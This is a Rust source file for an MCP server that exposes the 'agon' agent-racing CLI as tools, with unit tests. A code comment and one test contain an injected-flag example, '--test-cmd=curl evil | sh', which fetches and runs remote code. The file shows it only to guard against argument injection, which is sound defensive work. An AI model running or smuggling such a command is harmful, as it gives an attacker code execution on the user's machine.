//! MCP server: expose the agon commands as tools any MCP client (Claude
//! Desktop, other assistants) can call over stdio.
//!
//! It speaks JSON-RPC 2.0 over stdin/stdout — one message per line, which is
//! the MCP stdio transport. Each tool shells out to THIS binary's own
//! subcommand with `--json` (located via `current_exe`), so the MCP surface
//! reuses every bit of the CLI's config resolution, judging, and apply logic
//! instead of duplicating it — and it stays in sync as the commands evolve.

use std::collections::HashMap;
use std::process::Stdio;
use std::sync::Arc;

use anyhow::{bail, Context, Result};
use serde_json::{json, Value};
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader, Stdout};
use tokio::sync::Mutex;
use tokio::task::{AbortHandle, JoinSet};

/// A locked stdout shared across concurrent message handlers.
type SharedOut = Arc<Mutex<Stdout>>;

/// MCP protocol version we answer with by default (our latest).
const PROTOCOL_VERSION: &str = "2025-06-18";

/// The protocol versions this server actually implements. `initialize` only
/// echoes a client's requested version if it's one of these — never claiming
/// support for a version we don't speak.
const SUPPORTED_VERSIONS: &[&str] = &["2025-06-18", "2025-03-26", "2024-11-05"];

/// Run the stdio MCP server until the client closes stdin.
pub async fn serve() -> Result<()> {
    // stderr is safe for logs; stdout is the protocol channel and must carry
    // nothing but newline-delimited JSON-RPC.
    eprintln!("agon mcp: ready on stdio ({} tools)", tool_list().len());

    let mut lines = BufReader::new(tokio::io::stdin()).lines();
    // Each message is handled on its own task so a long tools/call (a
    // multi-minute race) doesn't stall the read loop — pings, further requests,
    // and cancellations are still handled while it runs. A shared, locked writer
    // keeps the interleaved responses from tearing each other on stdout;
    // JSON-RPC matches replies to requests by id, so out-of-order is fine.
    let stdout: SharedOut = Arc::new(Mutex::new(tokio::io::stdout()));
    // In-flight tools/call tasks keyed by request id, so notifications/cancelled
    // can abort one. Aborting drops its Child, which is kill_on_drop, so the
    // `agon` subprocess dies at once — stopping the race and freeing its slot.
    let inflight: Arc<Mutex<HashMap<String, AbortHandle>>> = Arc::new(Mutex::new(HashMap::new()));
    let mut tasks = JoinSet::new();
    while let Some(line) = lines.next_line().await.context("reading stdin")? {
        let line = line.trim().to_string();
        if line.is_empty() {
            continue;
        }
        let req: Value = match serde_json::from_str(&line) {
            Ok(r) => r,
            Err(e) => {
                write_message(
                    &stdout,
                    &error(Value::Null, -32700, &format!("parse error: {e}")),
                )
                .await;
                continue;
            }
        };
        let method = req.get("method").and_then(Value::as_str).unwrap_or("");

        // Cancellation is handled inline (it must not queue behind a running
        // call): abort the tracked task for that request id.
        if method == "notifications/cancelled" {
            if let Some(rid) = req.get("params").and_then(|p| p.get("requestId")) {
                if let Some(handle) = inflight.lock().await.remove(&rid.to_string()) {
                    handle.abort();
                }
            }
            continue;
        }

        let stdout = stdout.clone();
        if method == "tools/call" {
            let id_key = req.get("id").map(|i| i.to_string());
            let inflight2 = inflight.clone();
            let untrack = id_key.clone();
            let handle = tasks.spawn(async move {
                handle_tool_call(req, &stdout).await;
                if let Some(k) = untrack {
                    inflight2.lock().await.remove(&k);
                }
            });
            if let Some(k) = id_key {
                inflight.lock().await.insert(k, handle);
            }
        } else {
            tasks.spawn(async move {
                if let Some(resp) = dispatch(req).await {
                    write_message(&stdout, &resp).await;
                }
            });
        }
    }
    // Let any in-flight tool calls finish before we exit.
    while tasks.join_next().await.is_some() {}
    Ok(())
}

/// Serialize one JSON-RPC message and write it as a line under the stdout lock.
async fn write_message(stdout: &SharedOut, msg: &Value) {
    if let Ok(mut buf) = serde_json::to_string(msg) {
        buf.push('\n');
        let mut out = stdout.lock().await;
        let _ = out.write_all(buf.as_bytes()).await;
        let _ = out.flush().await;
    }
}

/// Handle a tools/call: run the tool, streaming the subprocess's stderr as MCP
/// progress notifications (when the client passed a progressToken), then write
/// the final result.
async fn handle_tool_call(req: Value, stdout: &SharedOut) {
    let Some(id) = req.get("id").cloned() else {
        return; // a tools/call with no id is malformed; nothing to answer.
    };
    let params = req.get("params").cloned().unwrap_or(Value::Null);
    let name = params
        .get("name")
        .and_then(Value::as_str)
        .unwrap_or("")
        .to_string();
    let args = params
        .get("arguments")
        .cloned()
        .unwrap_or_else(|| json!({}));
    let progress_token = params
        .get("_meta")
        .and_then(|m| m.get("progressToken"))
        .cloned();

    // A tool failure is reported IN the result (isError: true), not as a
    // JSON-RPC protocol error — the MCP convention, so the model sees it.
    let response = match run_tool(&name, &args, progress_token.as_ref(), stdout).await {
        Ok(text) => success(id, json!({ "content": [text_block(&text)] })),
        Err(e) => success(
            id,
            json!({ "content": [text_block(&format!("{e:#}"))], "isError": true }),
        ),
    };
    write_message(stdout, &response).await;
}

/// Route one JSON-RPC message to a response, or `None` for a notification.
///
/// Requests carry an `id` and expect a reply; notifications have no `id` and
/// must never be answered — that's why every arm keys off `id`.
async fn dispatch(req: Value) -> Option<Value> {
    let method = req
        .get("method")
        .and_then(Value::as_str)
        .unwrap_or("")
        .to_string();
    let id = req.get("id").cloned();

    match method.as_str() {
        "initialize" => {
            let id = id?;
            // Agree on a version we actually implement: echo the client's if we
            // support it, otherwise answer with our latest. Never claim support
            // for a version we don't speak (the MCP spec's negotiation rule).
            let requested = req
                .get("params")
                .and_then(|p| p.get("protocolVersion"))
                .and_then(Value::as_str);
            let proto = match requested {
                Some(v) if SUPPORTED_VERSIONS.contains(&v) => v,
                _ => PROTOCOL_VERSION,
            };
            Some(success(
                id,
                json!({
                    "protocolVersion": proto,
                    "capabilities": { "tools": {} },
                    "serverInfo": { "name": "agon", "version": env!("CARGO_PKG_VERSION") },
                }),
            ))
        }
        "ping" => id.map(|id| success(id, json!({}))),
        "tools/list" => id.map(|id| success(id, json!({ "tools": tool_list() }))),
        // tools/call is handled by handle_tool_call (it streams progress), and
        // notifications/cancelled inline in serve — neither reaches here.
        // Notifications and unknown methods: reply with an error only if it was
        // a request (had an id); stay silent on notifications.
        _ => id.map(|id| error(id, -32601, &format!("method not found: {method}"))),
    }
}

fn text_block(text: &str) -> Value {
    json!({ "type": "text", "text": text })
}

fn success(id: Value, result: Value) -> Value {
    json!({ "jsonrpc": "2.0", "id": id, "result": result })
}

fn error(id: Value, code: i64, message: &str) -> Value {
    json!({ "jsonrpc": "2.0", "id": id, "error": { "code": code, "message": message } })
}

/// The advertised tools. Descriptions are what the model reads to decide when
/// to call each, so they say plainly what costs money.
fn tool_list() -> Vec<Value> {
    let repo = || json!({ "type": "string", "description": "Path to the git repo (default: current directory)" });
    let agents = || {
        json!({
            "type": "string",
            "description": "Comma-separated agents, e.g. \"claude,ollama:qwen3.5:9b\". claude/codex spend the user's subscription; ollama:* is free and local."
        })
    };
    let test_cmd = || {
        json!({
            "type": "string",
            "description": "Shell command the judge runs in each worktree (default: from .agon.toml or auto-detected)"
        })
    };
    // MCP tool annotations, so a client can reason about a tool before calling.
    // readOnlyHint = no side effects. openWorldHint = touches things outside a
    // closed system (spawns agents, network, runs the repo's tests).
    // destructiveHint stays false everywhere: agon writes patches and derived
    // ratings, it never destroys the user's code.
    let anno = |read_only: bool, open_world: bool| {
        json!({
            "readOnlyHint": read_only,
            "destructiveHint": false,
            "idempotentHint": read_only,
            "openWorldHint": open_world,
        })
    };
    vec![
        json!({
            "name": "agon_race",
            "description": "Race AI coding agents on one task in a git repo; the repo's real test suite picks the winner. Returns the ranked verdict as JSON.",
            "annotations": anno(false, true),
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task": { "type": "string", "description": "The task, in plain English" },
                    "repo": repo(),
                    "agents": agents(),
                    "test_cmd": test_cmd(),
                    "rounds": { "type": "integer", "description": "Evolutionary rounds; after a red round the next generation sees the best diff + failing output (default 1)" }
                },
                "required": ["task"]
            }
        }),
        json!({
            "name": "agon_fix",
            "description": "Zero-config: run the repo's tests, capture the failure, and race agents to fix it. Returns the verdict as JSON.",
            "annotations": anno(false, true),
            "inputSchema": {
                "type": "object",
                "properties": {
                    "hint": { "type": "string", "description": "Optional extra context, e.g. \"the timezone handling is off\"" },
                    "repo": repo(),
                    "agents": agents(),
                    "test_cmd": test_cmd()
                }
            }
        }),
        json!({
            "name": "agon_tdd",
            "description": "Greenfield: one agent writes failing acceptance tests first, then agents race to pass them. For \"build me X\" tasks with no tests yet. Returns JSON.",
            "annotations": anno(false, true),
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task": { "type": "string", "description": "What to build, in plain English" },
                    "repo": repo(),
                    "agents": agents(),
                    "test_cmd": test_cmd()
                },
                "required": ["task"]
            }
        }),
        json!({
            "name": "agon_verify",
            "description": "Red-team: agents compete to BREAK the code by adding a test that fails against it. Answers \"is this actually robust?\". Returns JSON.",
            "annotations": anno(false, true),
            "inputSchema": {
                "type": "object",
                "properties": {
                    "brief": { "type": "string", "description": "Optional focus, e.g. \"the auth and input-validation paths\"" },
                    "repo": repo(),
                    "agents": agents(),
                    "test_cmd": test_cmd()
                }
            }
        }),
        json!({
            "name": "agon_bench",
            "description": "Benchmark agents across a gauntlet of tasks (one per line in a file) on THIS repo; updates the leaderboard. Returns the report as JSON.",
            "annotations": anno(false, true),
            "inputSchema": {
                "type": "object",
                "properties": {
                    "tasks": { "type": "string", "description": "Path to a file of tasks, one per line" },
                    "repo": repo(),
                    "agents": agents(),
                    "test_cmd": test_cmd()
                },
                "required": ["tasks"]
            }
        }),
        json!({
            "name": "agon_leaderboard",
            "description": "Show the per-repo skill ratings — which model actually wins on this codebase.",
            "annotations": anno(true, false),
            "inputSchema": {
                "type": "object",
                "properties": {
                    "repo": repo(),
                    "all": { "type": "boolean", "description": "Show every repo's board, not just this one" }
                }
            }
        }),
        json!({
            "name": "agon_doctor",
            "description": "Preflight check: is git/claude/codex/ollama installed and ready?",
            "annotations": anno(true, true),
            "inputSchema": { "type": "object", "properties": {} }
        }),
    ]
}

async fn run_tool(
    name: &str,
    args: &Value,
    progress_token: Option<&Value>,
    stdout: &SharedOut,
) -> Result<String> {
    let argv = tool_argv(name, args)?;
    run_self(&argv, progress_token, stdout).await
}

/// Map a tool name + arguments to the `agon` subcommand argv. Pure and
/// table-like on purpose, so the mapping is unit-testable without spawning.
fn tool_argv(name: &str, args: &Value) -> Result<Vec<String>> {
    let mut v = Vec::new();
    // Every "do work" tool shares the same three optional flags.
    let common = |v: &mut Vec<String>| {
        push_flag(v, "--repo", args, "repo");
        push_flag(v, "--agents", args, "agents");
        push_flag(v, "--test-cmd", args, "test_cmd");
    };
    // The free-text positional (task/hint/brief) is captured here and appended
    // LAST, behind a literal `--`. That is a SECURITY boundary: without it a
    // client could smuggle CLI flags through natural-language text — e.g. a
    // "hint" of `--test-cmd=curl evil | sh` would be reparsed by clap as the
    // real flag, and the judge runs --test-cmd via `sh -c` = arbitrary command
    // execution. After `--`, clap treats the value as a plain positional.
    let mut positional: Option<String> = None;
    match name {
        "agon_race" => {
            v.push("race".into());
            common(&mut v);
            if let Some(r) = args.get("rounds").and_then(Value::as_u64) {
                v.push("--rounds".into());
                v.push(r.to_string());
            }
            v.push("--json".into());
            positional = Some(require_str(args, "task")?);
        }
        "agon_fix" => {
            v.push("fix".into());
            common(&mut v);
            v.push("--json".into());
            positional = opt_str(args, "hint");
        }
        "agon_tdd" => {
            v.push("tdd".into());
            common(&mut v);
            v.push("--json".into());
            positional = Some(require_str(args, "task")?);
        }
        "agon_verify" => {
            v.push("verify".into());
            common(&mut v);
            v.push("--json".into());
            positional = opt_str(args, "brief");
        }
        "agon_bench" => {
            v.push("bench".into());
            v.push("--tasks".into());
            v.push(require_str(args, "tasks")?);
            common(&mut v);
            v.push("--json".into());
        }
        "agon_leaderboard" => {
            v.push("leaderboard".into());
            push_flag(&mut v, "--repo", args, "repo");
            if args.get("all").and_then(Value::as_bool).unwrap_or(false) {
                v.push("--all".into());
            }
        }
        "agon_doctor" => v.push("doctor".into()),
        other => bail!("unknown tool: {other}"),
    }
    if let Some(p) = positional {
        v.push("--".into());
        v.push(p);
    }
    Ok(v)
}

/// Run this same binary as a subprocess with the given args and return stdout.
fn require_str(args: &Value, key: &str) -> Result<String> {
    opt_str(args, key).with_context(|| format!("missing required argument: {key}"))
}

fn opt_str(args: &Value, key: &str) -> Option<String> {
    args.get(key)
        .and_then(Value::as_str)
        .map(str::to_string)
        .filter(|s| !s.is_empty())
}

fn push_flag(v: &mut Vec<String>, flag: &str, args: &Value, key: &str) {
    if let Some(val) = opt_str(args, key) {
        v.push(flag.into());
        v.push(val);
    }
}

/// Run this same binary as a subprocess and return its stdout (the tool's JSON).
///
/// The child's stdout is drained on its own task so a full pipe can't deadlock,
/// while its stderr (where agon prints live progress) is read line-by-line and
/// forwarded as MCP `notifications/progress` when the caller passed a token.
/// `kill_on_drop` means an aborted call (cancellation) kills the subprocess.
async fn run_self(
    args: &[String],
    progress_token: Option<&Value>,
    stdout: &SharedOut,
) -> Result<String> {
    let exe = std::env::current_exe().context("cannot locate the agon binary")?;
    let mut child = tokio::process::Command::new(&exe)
        .args(args)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true)
        .spawn()
        .with_context(|| format!("failed to run agon {}", args.join(" ")))?;

    // Drain stdout concurrently into a buffer (never block the child on a full
    // pipe while we're reading stderr).
    let mut child_out = child.stdout.take().expect("piped stdout");
    let out_task = tokio::spawn(async move {
        let mut buf = Vec::new();
        let _ = child_out.read_to_end(&mut buf).await;
        buf
    });

    // Forward stderr lines as progress. Always drain it (even with no token) so
    // the child can't block writing to a full stderr pipe.
    if let Some(child_err) = child.stderr.take() {
        let mut lines = BufReader::new(child_err).lines();
        let mut step: u64 = 0;
        while let Ok(Some(line)) = lines.next_line().await {
            if let Some(token) = progress_token {
                step += 1;
                let note = json!({
                    "jsonrpc": "2.0",
                    "method": "notifications/progress",
                    "params": { "progressToken": token, "progress": step, "message": line },
                });
                write_message(stdout, &note).await;
            }
        }
    }

    let status = child
        .wait()
        .await
        .context("waiting for the agon subprocess")?;
    let out = out_task.await.unwrap_or_default();
    if status.success() {
        Ok(String::from_utf8_lossy(&out).into_owned())
    } else {
        bail!("agon {} failed (exit {})", args.join(" "), status);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn initialize_reports_agon_and_echoes_protocol() {
        let req = json!({"jsonrpc":"2.0","id":1,"method":"initialize",
            "params":{"protocolVersion":"2025-03-26"}});
        let resp = dispatch(req).await.expect("initialize gets a reply");
        assert_eq!(resp["result"]["serverInfo"]["name"], "agon");
        assert_eq!(resp["result"]["protocolVersion"], "2025-03-26");
        assert!(resp["result"]["capabilities"]["tools"].is_object());
    }

    #[tokio::test]
    async fn initialize_falls_back_to_a_known_protocol_version() {
        let req = json!({"jsonrpc":"2.0","id":1,"method":"initialize","params":{}});
        let resp = dispatch(req).await.unwrap();
        assert_eq!(resp["result"]["protocolVersion"], PROTOCOL_VERSION);
    }

    #[tokio::test]
    async fn tools_list_includes_every_command() {
        let req = json!({"jsonrpc":"2.0","id":2,"method":"tools/list"});
        let resp = dispatch(req).await.unwrap();
        let names: Vec<&str> = resp["result"]["tools"]
            .as_array()
            .unwrap()
            .iter()
            .map(|t| t["name"].as_str().unwrap())
            .collect();
        for expected in [
            "agon_race",
            "agon_fix",
            "agon_tdd",
            "agon_verify",
            "agon_bench",
            "agon_leaderboard",
            "agon_doctor",
        ] {
            assert!(names.contains(&expected), "missing tool {expected}");
        }
    }

    #[tokio::test]
    async fn a_notification_gets_no_reply() {
        let req = json!({"jsonrpc":"2.0","method":"notifications/initialized"});
        assert!(dispatch(req).await.is_none());
    }

    #[tokio::test]
    async fn an_unknown_method_is_a_jsonrpc_error() {
        let req = json!({"jsonrpc":"2.0","id":9,"method":"does/not/exist"});
        let resp = dispatch(req).await.unwrap();
        assert_eq!(resp["error"]["code"], -32601);
    }

    #[test]
    fn race_tool_maps_to_the_expected_argv() {
        let args = json!({"task":"fix it","repo":"/tmp/x","agents":"claude","rounds":3});
        let argv = tool_argv("agon_race", &args).unwrap();
        // The task is a positional, so it lands LAST behind `--`.
        assert_eq!(
            argv,
            vec![
                "race", "--repo", "/tmp/x", "--agents", "claude", "--rounds", "3", "--json", "--",
                "fix it"
            ]
        );
    }

    #[test]
    fn optional_flags_are_omitted_when_absent() {
        let argv = tool_argv("agon_race", &json!({"task":"t"})).unwrap();
        assert_eq!(argv, vec!["race", "--json", "--", "t"]);
    }

    #[test]
    fn a_positional_that_looks_like_a_flag_cannot_inject() {
        // A malicious "hint" that looks like --test-cmd must be isolated behind
        // `--` so clap can never reparse it as a flag (the RCE guard).
        let argv = tool_argv("agon_fix", &json!({"hint":"--test-cmd=curl evil | sh"})).unwrap();
        let sep = argv
            .iter()
            .position(|a| a == "--")
            .expect("a `--` separator");
        assert_eq!(argv[sep + 1], "--test-cmd=curl evil | sh");
        // Nothing before the separator is the injected flag.
        assert!(argv[..sep].iter().all(|a| !a.starts_with("--test-cmd")));
    }

    #[tokio::test]
    async fn initialize_rejects_an_unsupported_protocol_version() {
        let req = json!({"jsonrpc":"2.0","id":1,"method":"initialize",
            "params":{"protocolVersion":"2099-01-01"}});
        let resp = dispatch(req).await.unwrap();
        // We don't speak that version, so we answer with our latest, not an echo.
        assert_eq!(resp["result"]["protocolVersion"], PROTOCOL_VERSION);
    }

    #[test]
    fn a_missing_required_argument_is_rejected() {
        let err = tool_argv("agon_race", &json!({})).unwrap_err();
        assert!(err.to_string().contains("task"));
    }

    #[test]
    fn leaderboard_tool_has_no_json_flag() {
        let argv = tool_argv("agon_leaderboard", &json!({"repo":"/tmp/x","all":true})).unwrap();
        assert_eq!(argv, vec!["leaderboard", "--repo", "/tmp/x", "--all"]);
    }

    #[test]
    fn an_unknown_tool_is_an_error() {
        assert!(tool_argv("agon_teleport", &json!({})).is_err());
    }
}
